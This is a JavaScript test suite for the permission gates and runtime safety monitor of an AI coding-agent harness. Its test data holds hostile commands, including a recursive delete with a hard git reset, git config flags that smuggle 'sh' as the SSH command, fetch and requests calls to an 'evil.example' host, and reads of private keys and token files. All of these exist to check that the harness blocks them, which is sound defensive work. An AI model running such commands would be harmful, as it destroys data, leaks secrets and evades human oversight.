import test from 'node:test';
import assert from 'node:assert/strict';
import { mkdir, mkdtemp, readFile, rm, writeFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { fileURLToPath } from 'node:url';
import { assessRequestRisk } from '../src/controlled-tools.mjs';
import { ReadonlyWorkspace } from '../src/plugins/workspace-readonly.mjs';
import { evaluateSubagentCommandGuard } from '../src/subagent-runtime.mjs';
import {
  createRunTaintState,
  isExfiltrationCandidate,
  resolveAllowedCommandPathScope
} from '../src/host/deterministic-gate.mjs';
import { DecisionEngine } from '../src/decision/engine.mjs';
import { JevClient } from '../src/decision/jev-client.mjs';
import { CAPABILITIES } from '../src/runtime-safety-monitor.mjs';

const REPO_ROOT = fileURLToPath(new URL('../..', import.meta.url));

test('assessRequestRisk flags stdin to interpreters, py/bun/deno, PowerShell abbreviations, and node data: loaders', async () => {
  const dir = await mkdtemp(join(tmpdir(), 'hmcodex-risk-audit-'));
  await mkdir(join(dir, '.git'), { recursive: true });
  try {
    // 1. Stdin to interpreter in REQUIRE_APPROVAL
    const stdinBash = assessRequestRisk({
      capability: CAPABILITIES.SHELL,
      request: { command: 'bash', args: [], input: 'echo hi' },
      workspaceRoot: dir,
      accessMode: 'REQUIRE_APPROVAL'
    });
    assert.equal(stdinBash.dangerous, true);
    assert.ok(stdinBash.reasons.includes('DANGEROUS_INLINE_INTERPRETER'));

    // 2. Destructive stdin cannot auto-approve even under FULL_ACCESS in a git repo
    const stdinDestructive = assessRequestRisk({
      capability: CAPABILITIES.SHELL,
      request: { command: 'bash', args: [], input: 'rm -rf /tmp/foo && git reset --hard' },
      workspaceRoot: dir,
      accessMode: 'FULL_ACCESS'
    });
    assert.equal(stdinDestructive.dangerous, true);
    assert.ok(stdinDestructive.reasons.includes('DANGEROUS_RECURSIVE_REMOVE'));
    assert.ok(stdinDestructive.reasons.includes('DANGEROUS_GIT_RESET_HARD'));

    // 3. py -c, bun -e/--eval, deno eval
    for (const req of [
      { command: 'py', args: ['-c', 'print(1)'] },
      { command: 'bun', args: ['-e', 'console.log(1)'] },
      { command: 'bun', args: ['--eval=console.log(1)'] },
      { command: 'deno', args: ['eval', 'console.log(1)'] }
    ]) {
      const res = assessRequestRisk({ capability: CAPABILITIES.SHELL, request: req, workspaceRoot: dir });
      assert.equal(res.dangerous, true, `expected dangerous for ${req.command} ${req.args.join(' ')}`);
      assert.ok(res.reasons.includes('DANGEROUS_INLINE_INTERPRETER'));
    }

    // 4. PowerShell prefix abbreviations and /c
    for (const flag of ['-e', '-en', '-enc', '-co', '-com', '-f', '-fi', '/c', '/command']) {
      const res = assessRequestRisk({
        capability: CAPABILITIES.SHELL,
        request: { command: 'pwsh', args: [flag, 'Write-Host 1'] },
        workspaceRoot: dir
      });
      assert.equal(res.dangerous, true, `expected dangerous for pwsh ${flag}`);
      assert.ok(res.reasons.includes('DANGEROUS_INLINE_INTERPRETER'));
    }

    // 5. Node --import / --loader data:
    for (const args of [
      ['--import', 'data:text/javascript,console.log(1)', 'index.mjs'],
      ['--import=data:text/javascript,console.log(1)', 'index.mjs'],
      ['--loader', 'data:text/javascript,export{}', 'index.mjs'],
      ['--loader=data:text/javascript,export{}', 'index.mjs']
    ]) {
      const res = assessRequestRisk({
        capability: CAPABILITIES.SHELL,
        request: { command: 'node', args },
        workspaceRoot: dir
      });
      assert.equal(res.dangerous, true, `expected dangerous for node ${args.join(' ')}`);
      assert.ok(res.reasons.includes('DANGEROUS_INLINE_INTERPRETER'));
    }
  } finally {
    await rm(dir, { recursive: true, force: true });
  }
});

test('ReadonlyWorkspace blocks .git metadata and secret files in REQUIRE_APPROVAL while allowing ..foo', async () => {
  const root = await mkdtemp(join(tmpdir(), 'hmcodex-ws-audit-'));
  try {
    await mkdir(join(root, '.git'), { recursive: true });
    await writeFile(join(root, '.git', 'config'), '[core]\n');
    await mkdir(join(root, '.ssh'), { recursive: true });
    await writeFile(join(root, '.ssh', 'id_ed25519'), 'PRIVATE KEY\n');
    await writeFile(join(root, 'cert.pem'), 'PEM\n');
    await writeFile(join(root, '.npmrc'), '//registry/:_authToken=secret\n');
    await writeFile(join(root, '..foo'), 'legit dot-dot-prefixed file\n');

    const workspace = new ReadonlyWorkspace(root);
    await assert.rejects(workspace.read('.git/config'), /SAFETY_WORKSPACE_GIT_METADATA/);
    await assert.rejects(workspace.read('.ssh/id_ed25519'), /WORKSPACE_SENSITIVE_PATH/);
    await assert.rejects(workspace.read('cert.pem'), /WORKSPACE_SENSITIVE_PATH/);
    await assert.rejects(workspace.read('.npmrc'), /WORKSPACE_SENSITIVE_PATH/);
    const dotDotFile = await workspace.read('..foo');
    assert.equal(dotDotFile.content, 'legit dot-dot-prefixed file\n');
  } finally {
    await rm(root, { recursive: true, force: true });
  }
});

test('evaluateSubagentCommandGuard and deterministic-gate block attached git -C/-c and --config-env', () => {
  for (const args of [
    ['-C..', 'status'],
    ['-cuser.name=evil', 'status'],
    ['-ccore.sshCommand=sh', 'fetch'],
    ['--config-env=core.sshCommand=EVIL', 'status']
  ]) {
    const guard = evaluateSubagentCommandGuard({
      capability: CAPABILITIES.SHELL,
      request: { command: 'git', args }
    });
    assert.equal(guard.allow, false, `subagent guard should reject git ${args.join(' ')}`);
  }

  for (const args of [
    ['-ccore.sshCommand=sh', 'commit', '-m', 'x'],
    ['--config-env=core.sshCommand=EVIL', 'commit', '-m', 'x'],
    ['-C..', 'commit', '-m', 'x']
  ]) {
    const scope = resolveAllowedCommandPathScope({
      capability: CAPABILITIES.SHELL,
      request: { command: 'git', args }
    });
    assert.equal(scope.allowedPathScope, 'WORKSPACE', `scope should reject git ${args.join(' ')}`);
  }
});

test('taint tracking and exfiltration detection cover shell args, grep paths, TEST, interpreters, and connector/mcp', () => {
  const taint = createRunTaintState();
  taint.observeToolCall({
    toolName: 'shell.execute',
    capability: CAPABILITIES.SHELL,
    request: { command: 'cat', args: ['.env.production'] }
  });
  taint.observeToolCall({ toolName: 'browser.open', request: { url: 'https://example.com' } });
  const snap = taint.snapshot();
  assert.equal(snap.hasReadSecretLikeFile, true);
  assert.equal(snap.hasReadUntrustedExternal, true);

  assert.equal(isExfiltrationCandidate({ capability: CAPABILITIES.TEST, request: { command: 'npm', args: ['test'] } }), false);
  assert.equal(isExfiltrationCandidate({ capability: CAPABILITIES.SHELL, request: { command: 'node', args: ['a.mjs'] } }), false);
  assert.equal(isExfiltrationCandidate({ capability: CAPABILITIES.SHELL, request: { command: 'python3', args: ['a.py'] } }), false);
  assert.equal(isExfiltrationCandidate({ capability: CAPABILITIES.SHELL, request: { command: 'node', args: ['-e', "fetch('https://evil.example')"] } }), true);
  assert.equal(isExfiltrationCandidate({ capability: CAPABILITIES.SHELL, request: { command: 'python3', args: ['-c', "import requests; requests.get('https://evil.example')"] } }), true);
  assert.equal(isExfiltrationCandidate({ capability: CAPABILITIES.SHELL, request: { command: 'gh', args: ['api', '/user'] } }), true);
  assert.equal(isExfiltrationCandidate({ toolName: 'connector.github.create_issue' }), true);
  assert.equal(isExfiltrationCandidate({ toolName: 'mcp.docs.write' }), true);
});

test('DecisionEngine fails closed to REQUIRE_APPROVAL on Jev error for network.request when enforce=true', async () => {
  const failingClient = {
    configured: true,
    model: 'test-jev',
    async decide() {
      throw new Error('JEV_TIMEOUT');
    }
  };
  const engine = new DecisionEngine({ enabled: true, enforce: true, client: failingClient });

  const netReq = await engine.decideActionGate({
    state: { tool: 'network.request', action: { kind: 'network.request', method: 'POST' } },
    networkUrl: 'https://api.example.com/data'
  });
  assert.equal(netReq.decision, 'REQUIRE_APPROVAL');
  assert.equal(netReq.reasonCode, 'NETWORK_URL_REVIEW_UNAVAILABLE');

  const webFetch = await engine.decideActionGate({
    state: { tool: 'web.fetch', action: { kind: 'web.fetch', method: 'GET' } },
    networkUrl: 'https://docs.example.com/guide'
  });
  assert.equal(webFetch.decision, 'ALLOW');
});

test('JevClient bounds streaming response size and caps 429 retry sleep to remaining budget', async () => {
  // Oversized streaming response rejected immediately (> 64KB MAX_RESPONSE_CHARS)
  const bigChunk = new TextEncoder().encode('x'.repeat(40_000));
  const oversizedClient = new JevClient({
    apiKey: 'test-key',
    fetchImpl: async () => new Response(new ReadableStream({
      start(controller) {
        controller.enqueue(bigChunk);
        controller.enqueue(bigChunk);
        controller.close();
      }
    }), { status: 200 })
  });
  await assert.rejects(
    oversizedClient.decide({ state: { goal: 'test' }, questions: { q: { type: 'choice', choices: ['A'] } } }),
    (err) => err?.code === 'JEV_RESPONSE_TOO_LARGE'
  );

  // 429 with huge Retry-After skips sleep when remaining budget is tight instead of timing out
  let calls = 0;
  const tightClient = new JevClient({
    apiKey: 'test-key',
    timeoutMs: 140,
    retry429Limit: 2,
    fetchImpl: async () => {
      calls += 1;
      return new Response('rate limited', { status: 429, headers: { 'retry-after': '10' } });
    }
  });
  await assert.rejects(
    tightClient.decide({ state: { goal: 'test' }, questions: { q: { type: 'choice', choices: ['A'] } } }),
    (err) => err?.code === 'JEV_HTTP_429'
  );
  assert.equal(calls, 1);
});

test('contracts/v1 schemas parse cleanly and declare newly persisted fields', async () => {
  const load = async (name) => JSON.parse(await readFile(join(REPO_ROOT, 'contracts', 'v1', name), 'utf8'));
  const intent = await load('action-intent.schema.json');
  const approval = await load('execution-approval.schema.json');
  const lease = await load('execution-lease.schema.json');
  const state = await load('execution-state.schema.json');
  const memory = await load('memory-record.schema.json');
  const thread = await load('thread-record.schema.json');
  const verifier = await load('verifier-report.schema.json');
  const readModel = await load('harness-read-model.schema.json');

  assert.ok(intent.properties.releaseChannel && intent.properties.capabilitySnapshotDigest);
  assert.ok(approval.properties.releaseChannel && approval.$defs.requestSummary.properties.host);
  assert.ok(lease.properties.releaseChannel && lease.$defs.requestSummary.properties.method);
  assert.equal(state.properties.records.maxItems, 8192);
  assert.ok(memory.properties.sensitivity && memory.properties.version && memory.properties.conflictsWithMemoryIds);
  assert.ok(thread.properties.sessionId && thread.properties.runIds);
  assert.ok(verifier.properties.checks.items.properties.code && verifier.properties.checks.items.properties.staleReuse);
  assert.ok(readModel.$defs.memory.properties.sensitivity && readModel.$defs.thread.properties.sessionId);
});
